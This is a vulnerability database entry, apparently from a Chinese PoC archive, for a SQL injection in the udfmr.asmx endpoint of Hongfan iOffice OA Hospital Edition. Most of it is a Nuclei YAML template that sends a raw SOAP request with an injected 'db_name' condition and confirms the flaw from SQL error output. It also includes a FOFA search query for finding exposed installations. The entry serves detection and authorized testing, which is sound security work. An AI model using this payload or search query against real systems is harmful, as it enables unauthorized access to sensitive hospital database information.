---
title: 'hongfan-ioffice-sqli: Hongfan OA udfmr.asmx - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongfan OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-sqli.yaml
biupoc_url: https://poc.biu.life/ti/e9kjkSVwskLek69FsCETGYESn4xrxA6Rz3Uv339Kye_4KRthQOLmuql5YqV2Su6ABDmRvDojPTF67BzxoC3mu_jYKlJHviblib7ovLIY2g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7988
- https://s4e.io/tools/hongfan-oa-sql-injection
- https://github.com/Sweelg/iOffice-udfmr-sqlvuln
- https://github.com/projectdiscovery/nuclei-templates/issues/7986
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# hongfan-ioffice-sqli: Hongfan OA udfmr.asmx - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e9kjkSVwskLek69FsCETGYESn4xrxA6Rz3Uv339Kye_4KRthQOLmuql5YqV2Su6ABDmRvDojPTF67BzxoC3mu_jYKlJHviblib7ovLIY2g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongfan OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in Hongfan iOffice 10 Hospital Edition, which can be exploited by attackers to obtain sensitive database information.

## PoC

```yaml
id: hongfan-ioffice-sqli

info:
  name: Hongfan OA udfmr.asmx - SQL injection
  author: SleepingBag945
  severity: high
  description: |
    There is a SQL injection vulnerability in Hongfan iOffice 10 Hospital Edition, which can be exploited by attackers to obtain sensitive database information.
  reference:
    - https://github.com/lal0ne/vulnerability/blob/main/%E7%BA%A2%E5%B8%86OA/iOffice_sqlscan/sql.py
    - https://github.com/MrWQ/vulnerability-paper/blob/master/bugs/%E3%80%90%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E3%80%91%E7%BA%A2%E5%B8%86%E5%8C%BB%E7%96%97%E4%BA%91%20OA%20udfmr.asmx%20SQL%20%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="红帆-ioffice"
  tags: hongfan,oa,sqli,vuln

http:
  - raw:
      - |
        POST /iOffice/prg/set/wss/udfmr.asmx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=utf-8
        SOAPAction: http://tempuri.org/ioffice/udfmr/GetEmpSearch

        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <GetEmpSearch xmlns="http://tempuri.org/ioffice/udfmr">
              <condition>1=db_name(1)</condition>
            </GetEmpSearch>
          </soap:Body>
        </soap:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "System.Data.SqlClient.SqlException:"
          - "nvarchar"
        condition: and

      - type: word
        part: header
        words:
          - "text/xml"

      - type: status
        status:
          - 500
# digest: 4b0a00483046022100a76e58c9ff13c350ce8bb5e407060e452bc1f7207d7c36e68372bdbb4018808a022100ad2b09859b4d8dd3dedf2f83bda743457aa4cb612f7b286b7674da10712a7248:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hongfan-ioffice-sqli-hongfan-oa-udfmr-asmx-sql-injection.yaml`](../../pocs/2025/2025_hongfan-ioffice-sqli-hongfan-oa-udfmr-asmx-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7988
- https://s4e.io/tools/hongfan-oa-sql-injection
- https://github.com/Sweelg/iOffice-udfmr-sqlvuln
- https://github.com/projectdiscovery/nuclei-templates/issues/7986
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
